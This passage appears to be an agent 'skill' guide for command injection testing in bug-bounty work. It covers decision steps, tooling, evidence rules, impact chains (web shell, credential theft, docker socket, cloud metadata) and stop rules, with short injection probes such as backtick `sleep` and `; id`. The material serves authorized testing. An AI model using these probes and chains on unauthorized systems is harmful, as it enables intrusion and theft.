   - Yes: the payload must be placed after the wrapper's own argument boundary (after `--`, as the
     command string, or in the exec argument). Test the wrapper's identity and ambient credentials.
7. Is execution confirmed in band (Test 2)?
   - Yes: capture the hit, enumerate the minimum (Test 12), price the effect, then report.
   - No but timing or callback fired: hand the proof to `blind-evidence-and-exfil` and continue
     exploration there; this skill's job is done.
8. Is the value stored and used later (second order)?
   - Yes: inject in the write request, then trigger the job or report that consumes it; the finding
     needs both requests and the stored value.
9. Is the sink a code-level evaluator rather than a shell (template, eval, deserializer)?
   - Yes: stop. That is `rce` or `ssti`; the payload family is different and the escape here is not
     the finding.

Stop when every parameter discovered in the feature has a verdict: executing, filtered and
bypassed, blind and handed off, or not a shell sink. Record each verdict, positive and negative.

## Tooling: Burp, commix and the in-image fallbacks

Every block above runs on curl, python3 and jq, which the image ships. The named tools are
conveniences, not the procedure.

| Tool | Status | What it adds | In-image substitute |
|---|---|---|---|
| curl, python3, jq, rg | shipped | The whole procedure | the blocks above |
| ffuf, arjun | shipped | Parameter and endpoint discovery | the Python harness in Test 1; wordlists from the image |
| nuclei | shipped | Class templates for known products | a fingerprint, then the manual probes; a template match is context, not a finding |
| interactsh-client | shipped | Public collaborator client | `oob_create` and `oob_hits`; the platform token is the only callback that counts for this task |
| Burp Suite and Intruder | operator install | Interception, match-and-replace, payload iteration | curl loops and the Python harness; recorded traffic in the platform |
| commix | operator install | Automated detection and exploitation | the character matrix and the decision tree; the scanner's payloads are invisible to the report, so re-run the winning payload by hand |
| Shell builtins (`time`, `$?`) | shipped | Wall-clock measurement for the delay probe | `curl -w '%{time_total}'` in every block above |

The operator installs, when a scanner is preferred over the blocks above. Pin and verify what you
install: a scanner runs your target's payloads and deserves the same care as the target.

```bash
# in-image path first: pip3 install --break-system-packages is required by the image's Python
python3 -m pip install --break-system-packages --user arjun 2>/dev/null || true   # already shipped
# commix: operator install from the official repository, not from a same-name package index entry
git clone --depth 1 https://github.com/commixproject/commix.git "$HOME/commix"
python3 "$HOME/commix/commix.py" --help | head -5
# Interactsh is already shipped; the platform collaborator is preferred because only its token
# counts for this task
interactsh-client -h 2>/dev/null | head -3 || true
```

Reading a scanner result: "not injectable" from a tool that only looks at the response body says
nothing about a blind sink, and a tool that writes a file to a webroot says nothing when the
webroot is not readable. Re-run every claimed positive by hand and capture it.

## Validation

1. Execution proof: the command output in band, or the blind handoff evidence from
   `blind-evidence-and-exfil`. A status code change is not execution proof.
2. The exact request that executed, with the injected fragment, next to the untouched baseline in
   the same capture.
3. The filter bypass, if any: which character or keyword was blocked, which representation passed,
   and a deterministic repeat of the winning shape.
4. Identity and platform: the user the command ran as (`id`, `whoami`), the host or container, and
   the kernel or Windows build when the report claims a platform.
5. The effect: durable state change, data read, credential access, or a callback attributed to the
   target, demonstrated by a second request rather than the first response alone.
6. Impact priced: which data the command reached, whose it is, how many records, which privilege the
   service account holds.
7. For wrappers, the wrapper identity and the ambient credentials it exposes, with the command that
   shows them.
8. Reproducibility: the same payload, same parameter, same encoding, run again after the first
   success.

## False positives

- A 500 or a stack trace on a malformed value: parser error, not injection, unless a second probe
  shows a command effect.
- A reflected payload in the response body: the value was echoed, not executed. Reflection is not
  execution.
- A timing difference on one request: network jitter, load and WAF tarpits all move latency. The
  blind skill's calibration decides; this skill does not call a single slow response a finding.
- A command name that appears in output because the page echoes the input, or because the error
  message quotes it.
- A filter that strips the separator but leaves the value intact: blocked is not vulnerable, and the
  WAF is not the finding.
- The same error class for benign and payload values: the application is validating the shape, so
  the payload never reached a shell. Test 3 applies before this conclusion, because a validator can
  itself execute.
- A command executed in a sandbox, container or honeypot that the program does not own or that
  contains no data: execution is real, impact is not. `honeypot_check` before escalating.
- Your own shell on your own host from a local reproduction: the finding is about the target's
  request path.
- An argument that changes the tool's behaviour but reaches no command and no data (for example a
  `--help` that only prints help): argument influence is not command injection unless the flag
  reaches an execution or file-write primitive.
- A second-order injection whose trigger job does not exist in production, only in a staging
  worker: scope the claim to the environment you demonstrated.

## Chain to impact

Command injection is a foothold; the finding needs the reach. End impact is one of: remote code
execution on the backend, file system read or write, database access through local clients,
internal network pivot, credential or token theft, or persistence on the host.

| Chain | Steps | Severity shape |
|---|---|---|
| Command execution to web shell | Write a shell into a web-readable, executable directory, request it, run one command | Critical |
| Command execution to credential theft | Read environment names and config paths, then one non-secret line that proves access; report the access, not the values | Critical |
| Command execution to cloud account | The instance role or metadata endpoint reached from the shell | Critical |
| Command execution to database access | The host's own client tools (`mysql`, `psql`, `redis-cli`) and the application's credentials reach the database | High to critical |
| Command execution to internal pivot | The host reaches an internal network the internet cannot; prove with one request to an allowed internal target | High to critical |
| Argument injection to file read | The tool's option reads a file the app should not expose | High |
| Wrapper escape to privilege escalation | sudo or docker group membership turns the service account into root or host access | Critical |
| Second-order injection to scheduled execution | The stored value is executed by a cron or report job as a different user | High to critical |
| Container boundary to host | Docker socket or a mounted credential path from the shell | Critical |
| Validator side effect to unauthenticated execution | A pre-auth validator executes before rejecting, as in the certificate CN case | Critical |

Examples from public research, with identifiers removed: a single-command payload in an X.509
common name executed as root during certificate validation while the appliance reported the
certificate as rejected (given-019, synack-056, given-004); a retired upload endpoint executed
commands as root while answering a fixed 400 to every request (given-003); an appliance endpoint
echoed the parameter and executed it (given-006, synack-062); an unauthenticated admin command
value pulled from legacy source turned a bypass into a config and credential dump (synack-050); a
webshell written through an upload handler gave RCE (synack-026, synack-006); and a CI workflow
interpolated an issue title into a script, giving command execution with repository secrets
(vendor-031).

## Evidence bar

The recorder's minimum for a command injection finding:

- The executing request and the baseline, raw and adjacent, differing only in the injected
  fragment; both with status, length, body hash and timestamp.
- The output or the side effect: the exact lines from `id`, `whoami`, `hostname`, `uname -a` or the
  file listing, quoted, not summarised.
- The permission context: which user, host, container and platform, from the command output.
- The filter and bypass story when a filter existed: the blocked representation, the passing one,
  and the deterministic repeat.
- For a blind sink, the callback token and hit fields from `blind-evidence-and-exfil`'s protocol; a
  finding in a blind class without a recorded callback is quarantined at filing time. The token is
  quoted in the evidence so the gate can match it to this task's hits.
- For an argument injection, the tool, the argument that mattered, and the effect it produced.
- For a wrapper, the wrapper, the ambient credentials, and the command that shows them.
- For a second-order bug, both requests, the stored value and the trigger, in order.
- The negative rows: parameters probed and closed, with the payload and the response class, as one
  `record_fact` batch with `confidence` honest (`observed` only when the means were exhausted).

Rejected as evidence: one crafted request and a status code; a reflected payload; a scanner report
with no captured request; a timing observation without the blind protocol; a command executed only
in a local reproduction; a claim about data that was never read; a wrapper escape claimed from a
command that the wrapper never ran.

## Platform execution path

1. `chain-building` with `vulnclass="command-injection"` before the first payload, for the chain
   skeleton and the proof bar; fall back to `text` with the feature description when the name does
   not resolve.
2. `program_intel` with `action="scope"`, `platform` and `handle` to confirm the host and the class
   are in scope and payable; `action="detail"` when severity or policy is contested.
3. `insert_assets` for the endpoint that carries the parameter, once a live check shows it exists:
   `url` plus upper-case `method`; keep hosts outside the task scope as facts, never assets, because
   insertion auto-scopes the host it is given.
4. `traffic_search` with `host` and `contains` (or `body_contains`) to find the executing request and
   the baseline; `traffic_get` with the row `id` for the raw pair; `traffic_blob` with the `hash` when
   a body was truncated. Check traffic before re-sending the same request.
5. `obsidra_test_account` when the sink is behind a login: `action="plan"` then `action="register"`
   with `max_accounts=2` so the injection is tested from a controlled, low-privilege identity;
   `action="email_check"` for a verification mail; `action="delete"` when the engagement ends. Two
   identities let you show whether the escape changes with role.
6. `oob_create` and `oob_hits` for the blind path: `purpose` names the sink, `ttl_minutes` bounds the
   window, `configured` is read before relying on it, and `oob_hits` uses `token`, `after_id` and
   `wait_seconds`. The proof protocol and data carriage are `blind-evidence-and-exfil`'s.
7. `record_fact` once per verdict: `summary` is the classification (in band, filtered and bypassed,
   blind and handed off, not a shell sink), `detail` carries the request shape, the payload family
   and the response class, `evidence` is the one line with the output or the negative, `confidence`
   is `observed` or `inferred`. Batch the negatives in `facts[]`.
8. `report_finding` with `vulnclass`, a `name` that is class plus endpoint and parameter within 96
   characters, `severity`, `summary`, `evidence` (the output and the effect), `description` (the
   root cause in deliverable prose), `impact` (the account, data and privilege reached),
   `remediation`, `asset_ids`, `intent_id`, and `traffic_refs` with roles `baseline`, `proof`,
   `verification` and `supporting`.
9. `bind_finding_traffic` with the standalone `finding_id` returned by `report_finding` and the
   verified `traffic_refs`, then `get_finding_traffic` and `update_finding_report` with the
   `evidence_version` actually read.
10. `list_findings` or `list_task_findings` before filing to confirm the same sink is not already
    reported; one root cause, one finding, with sibling parameters as variants.
11. `honeypot_check` before escalating on an unfamiliar host or before a broad command sweep;
    `chain-building` on the escalation class, then `update_finding_escalation` and
    `confirm_finding_escalation` when the chain reaches infrastructure or credentials.

## Corpus basis

Mechanisms above that come from a public write-up, with the record id in `WRITEUP-CORPUS.jsonl`:

| Id | What it establishes here |
|---|---|
| `given-003` | A constant HTTP 400 with a fixed body is not a negative: a retired upload handler executed commands as root while answering identically to the benign request. Discovery needs a non-response channel. |
| `given-004` | Validation runs the value before it renders a verdict, so a rejection can be a success signal. This is Test 3's whole premise and the reason a validator is not a control. |
| `given-006` | The `ReaderNo` parameter was concatenated into a system command while the endpoint echoed it back as JSON; `sleep` in backticks measured 5.258s and 10.256s with an unchanged body. Backtick substitution first on appliance-style sinks. |
| `given-007` | Proportionality makes timing proof: doubling the sleep doubled the wall time, and the difference is additive. One delay is not evidence; the blind skill owns the protocol that turns this into proof. |
| `given-008` | A conditional probe asks the platform question from inside the payload (`uname | grep Linux && sleep 5`); the false branch must return at baseline. |
| `given-009` | The command's stdout can leave as a hostname; timing proves execution and a second channel carries the value. Channel and carriage belong to `blind-evidence-and-exfil`. |
| `given-019` | A command substitution inside an X.509 common name executed during certificate validation, before the certificate was rejected, as root and unauthenticated. The rejected verdict was the success signal. |
| `synack-056` | The same Mitel MiCollab case from the validation angle: an object whose purpose is to establish trust was itself attacker input, and the validator had a side effect. |
| `synack-062` | The appliance case as side-channel proof: a template that needed an in-band channel could not confirm it, timing and a callback did. A template miss is context, not a result. |
| `synack-050` | Admin command values recovered from legacy source turned a weak bypass into a config and credential dump: enumerate the command vocabulary of the product, not just the separator. |
| `synack-026` | An upload handler wrote into an executable directory and produced a webshell running `ipconfig /all`: the upload-to-RCE chain shape in Chain to impact. |
| `synack-006` | Validation checked content type and magic bytes but left the extension, and the processing pipeline preserved the payload bytes: check which half of the value the validator owns. |
| `vendor-031` | Untrusted event data interpolated into a CI script executes with repository secrets: the post-injection environment is where the impact is priced. |

## Pro tips

1. Start with a quiet probe: one delay or one harmless command, not a payload spray. A WAF learns
   from the first noisy request, and so does the application's error log.
2. Test the metacharacter matrix before the injection: the characters the application strips are the
   characters the report must name.
3. Test both a literal separator and its encoded form (`;` and `%0a`): some applications strip one
   and not the other, and the difference tells you where the decode happens.
4. A single slow response is not a finding; a delay that scales with the value is. That rule is
   `blind-evidence-and-exfil`'s protocol and it is the difference between a report and a retraction.
5. On unknown systems, backticks are the most portable substitution, then `$()` and pipes.
6. The application's error message is a map of its filters: the token it names is usually the token
   it blocks.
7. An argument is not a separator: when the sink is a fixed tool, the tool's own flags are the
   payload, and `shell=False` does not help if the tool reads a file or runs a hook from an argument.
8. Test the operating system and the shell family before the command set: the same payload family is
   wrong on cmd.exe, and a Windows target never answers a Unix command.
9. If the command runs in a container, one probe for the docker socket and the mounted credentials
   path; that is where the severity jumps from high to critical.
10. Keep the injected fragment identical across the baseline and the hit; a report whose two requests
   differ in three fields cannot prove which one executed.
11. After the first confirmed command, test the sibling parameters and sibling routes from the same
    client artifact: the reason the first one was unguarded applies to the next one (given-005).

## Boundaries and stop rules

- Prove execution on the parameter you found, not by scanning every route with the same payload.
  One sink, one proof, then the next parameter.
- Destructive commands, persistence, lateral scanning and bulk data reads are out of scope unless
  the program says otherwise and the finding needs them. A capability demonstrated once is enough.
- Read the minimum that proves the claim: one config line, one user, one path. Never dump a table,
  a credential store or customer data to make the screenshot look better.
- No reverse shell against production, no backdoor, no log clearing. These turn a bounty into an
  incident and destroy the evidence.
- When the response is silent, stop iterating payloads and hand off to `blind-evidence-and-exfil`;
  a hundred blind `; id` requests are not a proof and they are not a finding.
- When the sink is a code evaluator, stop and switch class: the payload grammar is `rce` or `ssti`,
  and claiming injection there mis-scopes the report.
- Record the negatives as facts so the next worker does not repeat them, including which characters
  were stripped and which request shape was rejected.

## Summary

Command injection is a two-parser problem: find the value that reaches a shell string, classify the
context and the quote layer, probe one metacharacter at a time, and confirm with the smallest
command that shows who ran and where. Filters are families to work through, not walls; wrappers and
arguments change where the payload goes, not whether it executes. When the response is silent, the
proof moves to `blind-evidence-and-exfil` and the extraction to `blind-oracle-harness`, and the
report is built on the executing request, the effect it produced, and the account that produced it.
